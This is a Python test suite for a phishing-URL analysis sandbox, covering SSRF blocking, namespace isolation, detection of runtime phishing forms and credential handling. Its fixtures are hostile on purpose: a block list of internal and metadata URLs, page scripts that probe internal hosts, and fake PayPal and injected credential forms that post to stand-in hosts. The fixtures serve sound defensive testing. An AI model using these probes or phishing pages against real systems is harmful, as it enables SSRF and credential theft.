"""Sandbox / SSRF tests. The isolation tests need root + namespaces + chromium; they are skipped (not faked) where the host lacks them."""
import json
import os
import socket
import subprocess
import sys
import threading
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
os.environ.setdefault("SANDBOX_EXTERNAL_CONTAINMENT", "1")   # lab host: this machine is the throw-away container
from hyper.sandbox import egress, runner


class Ssrf(unittest.TestCase):
    BAD = ["http://127.0.0.1/", "http://localhost:8080/", "http://169.254.169.254/latest/meta-data/", "http://2130706433/", "http://0x7f.0.0.1/",
           "http://[::1]/", "http://[::ffff:127.0.0.1]/", "http://10.0.0.5/", "http://172.16.0.1/", "http://192.168.1.1/", "http://100.64.0.1/",
           "http://0/", "http://metadata.google.internal/", "http://[fd00:ec2::254]/", "http://[::ffff:a9fe:a9fe]/", "file:///etc/passwd",
           "ftp://example.com/", "gopher://127.0.0.1/", "http://user:pw@1.1.1.1/", "http://1.1.1.1:22/", "http://1.1.1.1:6379/"]

    def test_all_internal_forms_refused(self):
        for u in self.BAD:
            ok, why = egress.check_url(u)
            self.assertFalse(ok, u)

    def test_public_address_allowed(self):
        self.assertTrue(egress.check_url("http://1.1.1.1/")[0])
        self.assertTrue(egress.check_url("https://8.8.8.8:8443/x")[0])

    def test_runner_refuses_before_starting_anything(self):
        r = runner.analyze("http://169.254.169.254/latest/meta-data/")
        self.assertEqual(r["status"], "refused")


@unittest.skipUnless(runner.available()[0], "sandbox prerequisites missing: " + runner.available()[1])
class Isolation(unittest.TestCase):
    def test_empty_network_namespace_cannot_reach_host_services(self):
        srv = socket.socket(); srv.bind(("0.0.0.0", 0)); srv.listen(5); port = srv.getsockname()[1]; hits = []
        srv.settimeout(0.5)

        def acc():
            end = time.time() + 6
            while time.time() < end:
                try:
                    c, a = srv.accept(); hits.append(a); c.close()
                except OSError:
                    pass
        t = threading.Thread(target=acc, daemon=True); t.start()
        code = ("import socket,sys\nfor h in ('127.0.0.1','%s'):\n  s=socket.socket(); s.settimeout(2)\n  try: s.connect((h,%d)); print('CONNECTED',h)\n  except OSError as e: print('blocked',h)\n" %
                (socket.gethostbyname(socket.gethostname()), port))
        out = subprocess.run(["unshare", "--net", "--pid", "--fork", "--mount-proc", sys.executable, "-c", code], capture_output=True, text=True, timeout=20).stdout
        t.join()
        self.assertNotIn("CONNECTED", out); self.assertEqual(hits, [])

    def test_hostile_page_cannot_reach_internal_targets_and_is_contained(self):
        srv = socket.socket(); srv.bind(("0.0.0.0", 0)); srv.listen(5); port = srv.getsockname()[1]; hits = []
        srv.settimeout(0.5); stop = []

        def acc():
            while not stop:
                try:
                    c, a = srv.accept(); hits.append(a); c.close()
                except OSError:
                    pass
        t = threading.Thread(target=acc, daemon=True); t.start()
        me = socket.gethostbyname(socket.gethostname())
        html = """<html><body><script>
        const targets=['http://127.0.0.1:%(p)d/','http://localhost:%(p)d/','http://%(me)s:%(p)d/','http://169.254.169.254/latest/meta-data/','http://10.0.0.1/','http://[::1]:%(p)d/','http://2130706433:%(p)d/'];
        window.__r=[]; Promise.all(targets.map(u=>fetch(u,{mode:'no-cors'}).then(()=>window.__r.push('OK '+u)).catch(()=>window.__r.push('fail '+u)))).then(()=>{
          try{ const w=new WebSocket('ws://127.0.0.1:%(p)d/'); w.onopen=()=>window.__r.push('WSOPEN'); }catch(e){}
          setTimeout(()=>{document.body.setAttribute('data-res', window.__r.join('|'))},1500); });
        alert('x'); prompt('pw?'); window.open('http://127.0.0.1:%(p)d/pop');
        const a=document.createElement('a'); a.href='data:text/plain,hi'; a.download='x.txt'; document.body.appendChild(a); a.click();
        document.body.insertAdjacentHTML('beforeend','<form action="https://evil.example/x"><input type=password name=p></form>');
        </script></body></html>""" % {"p": port, "me": me}
        r = runner.analyze("http://sandbox-test.example/", timeout=20, _test_html=html)
        time.sleep(1); stop.append(1); t.join()
        self.assertEqual(r["status"], "ok", r)
        self.assertEqual(hits, [], "the sandboxed page reached a host service")
        self.assertTrue(all(not e["allowed"] for e in r["egress"] if e["host"] in ("127.0.0.1", "localhost", me, "169.254.169.254", "10.0.0.1")))
        self.assertEqual(r["dom_stats"]["pw"], 1)                      # the DOM after execution shows the injected credential form
        self.assertGreaterEqual(len(r["dialogs"]), 1)                  # dialogs were dismissed, not blocking
        import re
        res = re.search(r'data-res="([^"]*)"', r["dom_html"])
        self.assertIsNotNone(res, "page script did not finish its probes")
        self.assertNotIn("WSOPEN", res.group(1))
        # a no-cors fetch that gets the proxy's own 403 page resolves as "OK" (opaque); what matters is that the proxy refused and nothing arrived
        refused = {e["host"] for e in r["egress"] if not e["allowed"]}
        self.assertIn("10.0.0.1", refused)      # 169.254.x / 127.x bypass the proxy inside Chromium but the empty netns has no route for them

    def test_cpu_bomb_is_killed_and_workdir_removed(self):
        import glob
        before = set(glob.glob("/tmp/hp-sbx-*"))
        html = "<html><body><script>while(true){}</script></body></html>"
        t0 = time.time()
        r = runner.analyze("http://sandbox-test.example/", timeout=8, _test_html=html)
        self.assertLess(time.time() - t0, 25)
        self.assertIn(r["status"], ("ok", "error"))
        time.sleep(1)
        self.assertEqual(set(glob.glob("/tmp/hp-sbx-*")) - before, set())
        left = subprocess.run(["pgrep", "-f", "hp-sbx-"], capture_output=True, text=True).stdout.strip()
        self.assertEqual(left, "", "browser processes left behind")


if __name__ == "__main__":
    unittest.main()


@unittest.skipUnless(runner.available()[0], "sandbox prerequisites missing")
class DynamicLayer(unittest.TestCase):
    """Static page looks harmless; JavaScript builds a credential form at runtime. Static analysis alone must miss it, the dynamic layer must catch it."""
    HTML = ("<html><head><title>Account verification</title></head><body><h1>Verify your PayPal account</h1><div id=r></div><script>"
            "setTimeout(()=>{document.getElementById('r').innerHTML='<form action=\"https://collect.example.top/p.php\" method=post>"
            "<input name=email placeholder=Email><input type=password name=pw placeholder=Password><button>Sign in</button></form>';},200);"
            "prompt('Enter code');</script></body></html>")

    def _run(self, dynamic_on):
        from unittest import mock
        from hyper import config
        from hyper.analysis import content
        url = "http://sandbox-test.example/"
        real = runner.analyze
        with mock.patch.object(config, "DYNAMIC_ANALYSIS", dynamic_on), mock.patch.object(config, "DYNAMIC_ENABLED", True), \
             mock.patch.object(content, "fetch", return_value=(url, 200, self.HTML, [url])), \
             mock.patch.object(runner, "analyze", lambda u, timeout=25, upstream=None, _test_html=None: real(u, timeout, upstream, _test_html=self.HTML)):
            return content.analyze(url, lambda h: (".".join(h.split(".")[-2:]), None) and ".".join(h.split(".")[-2:]))

    def test_layer_disabled_by_default_leaves_no_dynamic_section(self):
        from unittest import mock
        from hyper import config
        from hyper.analysis import content
        url = "http://sandbox-test.example/"
        with mock.patch.object(config, "DYNAMIC_ENABLED", False), mock.patch.object(content, "fetch", return_value=(url, 200, self.HTML, [url])):
            r = content.analyze(url, lambda h: ".".join(h.split(".")[-2:]))
        self.assertNotIn("dynamic", r)

    def test_dynamic_off_reports_skipped_and_misses_runtime_form(self):
        r = self._run(False)
        self.assertEqual(r["dynamic"]["status"], "skipped")
        self.assertNotIn("dynamic_password_field", {e["type"] for e in r["evidence"]})

    def test_dynamic_on_finds_runtime_credential_form(self):
        r = self._run(True)
        self.assertEqual(r["dynamic"]["status"], "ok", r["dynamic"])
        kinds = {e["type"] for e in r["evidence"]}
        self.assertIn("dynamic_password_field", kinds); self.assertIn("dialogs", kinds)
        self.assertGreater(r["dynamic"]["rendered_prob_phishing"], 0.5)


@unittest.skipUnless(runner.available()[0], "sandbox prerequisites missing")
class RemoteService(unittest.TestCase):
    """The web app talks to a separate sandbox service over HTTP with a bearer token; wrong/missing token is refused."""
    def test_service_roundtrip_and_auth(self):
        import requests
        from unittest import mock
        from hyper import config
        from hyper.sandbox import service
        os.environ["SANDBOX_TOKEN"] = "t0ken-for-test"
        srv = service.make_server("127.0.0.1", 0); port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        base = f"http://127.0.0.1:{port}"
        try:
            self.assertEqual(requests.post(base + "/analyze", json={"url": "http://1.1.1.1/"}).status_code, 401)
            self.assertEqual(requests.post(base + "/analyze", json={"url": "http://1.1.1.1/"}, headers={"Authorization": "Bearer nope"}).status_code, 401)
            r = requests.post(base + "/analyze", json={"url": "http://169.254.169.254/"}, headers={"Authorization": "Bearer t0ken-for-test"}).json()
            self.assertEqual(r["status"], "refused")
            from hyper.analysis import dynamic
            with mock.patch.object(config, "SANDBOX_URL", base), mock.patch.object(config, "SANDBOX_TOKEN", "t0ken-for-test"):
                d = dynamic.run("http://10.0.0.1/", 0, lambda h: h)
            self.assertEqual(d["status"], "refused")
            with mock.patch.object(config, "SANDBOX_URL", base), mock.patch.object(config, "SANDBOX_TOKEN", "wrong"):
                d = dynamic.run("http://1.1.1.1/", 0, lambda h: h)
            self.assertEqual(d["status"], "error")
        finally:
            srv.shutdown()


class VercelBackend(unittest.TestCase):
    def test_private_targets_never_reach_the_sandbox(self):
        from unittest import mock
        from hyper.sandbox import vbox
        with mock.patch("subprocess.run", side_effect=AssertionError("must not spawn")):
            for u in ("http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:8080/", "http://10.0.0.5/", "file:///etc/passwd"):
                self.assertEqual(vbox.analyze(u)["status"], "refused")

    def test_credentials_only_go_to_the_child_and_errors_do_not_leak(self):
        from unittest import mock
        from hyper import config
        from hyper.sandbox import vbox
        seen = {}

        def fake(cmd, env=None, **kw):
            seen["env"] = env
            class P: stdout = b'{"status": "error", "reason": "vercel sandbox call failed (X)"}\n'
            return P()
        with mock.patch.object(config, "VBOX_TOKEN", "tok_secret"), mock.patch.object(config, "VBOX_TEAM", "team_x"), \
                mock.patch.object(config, "VBOX_PROJECT", "prj_x"), mock.patch("subprocess.run", fake), \
                mock.patch("hyper.sandbox.egress.resolve_public", return_value=("93.184.216.34", "")):
            r = vbox.analyze("http://example.com/")
        self.assertEqual(r["status"], "error")
        self.assertNotIn("tok_secret", json.dumps(r))
        self.assertEqual(seen["env"]["VERCEL_TOKEN"], "tok_secret")
        self.assertNotIn("HYPER_VBOX_TOKEN", seen["env"])

    def test_child_gets_the_apps_import_path(self):
        """Vercel keeps packages outside site-packages; the child must inherit sys.path (no -I) or `import vercel` fails."""
        from unittest import mock
        from hyper import config
        from hyper.sandbox import vbox
        seen = {}

        def fake(cmd, env=None, **kw):
            seen["cmd"], seen["env"] = cmd, env
            class P: stdout = b'{"status": "ok"}\n'
            return P()
        with mock.patch.object(config, "VBOX_TOKEN", "t"), mock.patch.object(config, "VBOX_TEAM", "t"), mock.patch.object(config, "VBOX_PROJECT", "p"), \
                mock.patch("subprocess.run", fake), mock.patch("hyper.sandbox.egress.resolve_public", return_value=("93.184.216.34", "")):
            vbox.analyze("http://example.com/")
        self.assertNotIn("-I", seen["cmd"])
        self.assertIn(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(vbox.__file__)))), seen["env"]["PYTHONPATH"].split(os.pathsep))


from unittest import mock  # noqa: E402
from hyper import config  # noqa: E402


class VercelOidcAndBootstrap(unittest.TestCase):
    def test_oidc_preferred_over_token_trio(self):
        from hyper.sandbox import vbox
        seen = {}

        def fake(cmd, env=None, **kw):
            seen["env"] = env
            return mock.Mock(stdout=b'{"status": "ok"}\n')
        with mock.patch.object(config, "VBOX_TOKEN", "old_other_account_token"), mock.patch.object(config, "VBOX_TEAM", "team_other"), \
                mock.patch.object(config, "VBOX_PROJECT", "prj_other"), mock.patch.object(vbox, "_oidc", lambda: "oidc.jwt.value"), \
                mock.patch("subprocess.run", fake), mock.patch("hyper.sandbox.egress.resolve_public", lambda *a, **k: ("93.184.216.34", "")):
            vbox.analyze("http://example.com/")
        self.assertEqual(seen["env"]["VERCEL_OIDC_TOKEN"], "oidc.jwt.value")
        for k in ("VERCEL_TOKEN", "VERCEL_TEAM_ID", "VERCEL_PROJECT_ID"):
            self.assertNotIn(k, seen["env"])            # the mismatched manual trio is never used when OIDC exists

    def test_available(self):
        from hyper.sandbox import vbox
        with mock.patch.object(config, "VBOX_TOKEN", ""), mock.patch.object(vbox, "_oidc", lambda: ""):
            self.assertFalse(vbox.available())
        with mock.patch.object(vbox, "_oidc", lambda: "x"):
            self.assertTrue(vbox.available())

    def test_bundle_has_code_and_valid_scripts_but_no_secrets(self):
        import importlib.util, io, subprocess, tarfile, tempfile
        spec = importlib.util.spec_from_file_location("vj", os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "hyper", "sandbox", "vbox_job.py"))
        vj = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(vj)
        with tarfile.open(fileobj=io.BytesIO(vj.bundle()), mode="r:gz") as t:
            names = set(t.getnames())
            self.assertTrue({"hyper/sandbox/cli.py", "hyper/sandbox/runner.py", "hyper/sandbox/egress.py", "hyper/sandbox/worker.py", "setup.sh", "run.sh"} <= names)
            self.assertNotIn("hyper/sandbox/vbox.py", names)       # the app-side client (credentials handling) never goes into the VM
            for n in names:
                body = t.extractfile(n).read().decode() if t.getmember(n).isfile() else ""
                for bad in ("VERCEL_TOKEN", "OIDC", "HYPER_VBOX"):
                    self.assertNotIn(bad, body, n)
        for name, script in (("setup", vj.SETUP_SH), ("run", vj.RUN_SH)):
            with tempfile.NamedTemporaryFile("w", suffix=".sh") as f:
                f.write(script); f.flush()
                self.assertEqual(subprocess.run(["bash", "-n", f.name]).returncode, 0, name)


class TokenDiscovery(unittest.TestCase):
    def _job(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location("vj2", os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "hyper", "sandbox", "vbox_job.py"))
        vj = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(vj)
        return vj

    def test_team_and_project_are_found_from_the_tokens_own_account(self):
        vj = self._job()
        calls = []

        def fake_api(path, token):
            calls.append(path)
            if path.startswith("/v2/teams"):
                return {"teams": [{"id": "team_mine"}]}
            if path.startswith("/v2/user"):
                return {"user": {"defaultTeamId": "team_mine"}}
            if path == "/v9/projects/hyperphish?teamId=team_mine":
                return {"id": "prj_mine"}
            raise RuntimeError("404")
        env = {"VERCEL_TOKEN": "tok", "HYPER_PROJECT_NAME": "hyperphish"}
        with mock.patch.dict(os.environ, env, clear=True), mock.patch.object(vj, "_api", fake_api):
            self.assertEqual(vj.resolve_credentials(), "token")
            self.assertEqual((os.environ["VERCEL_TEAM_ID"], os.environ["VERCEL_PROJECT_ID"]), ("team_mine", "prj_mine"))

    def test_project_not_visible_fails_cleanly(self):
        vj = self._job()

        def fake_api(path, token):
            if path.startswith("/v2/teams"):
                return {"teams": [{"id": "team_a"}]}
            if path.startswith("/v2/user"):
                return {"user": {}}
            raise RuntimeError("404")
        with mock.patch.dict(os.environ, {"VERCEL_TOKEN": "tok"}, clear=True), mock.patch.object(vj, "_api", fake_api):
            with self.assertRaises(RuntimeError):
                vj.resolve_credentials()

    def test_oidc_skips_discovery(self):
        vj = self._job()
        with mock.patch.dict(os.environ, {"VERCEL_OIDC_TOKEN": "x"}, clear=True), mock.patch.object(vj, "_api", side_effect=AssertionError("no api call")):
            self.assertEqual(vj.resolve_credentials(), "oidc")



class CollectionRemoved(unittest.TestCase):
    def test_no_public_collect_route(self):
        from hyper import create_app
        self.assertEqual(create_app().test_client().get("/collect/status").status_code, 404)
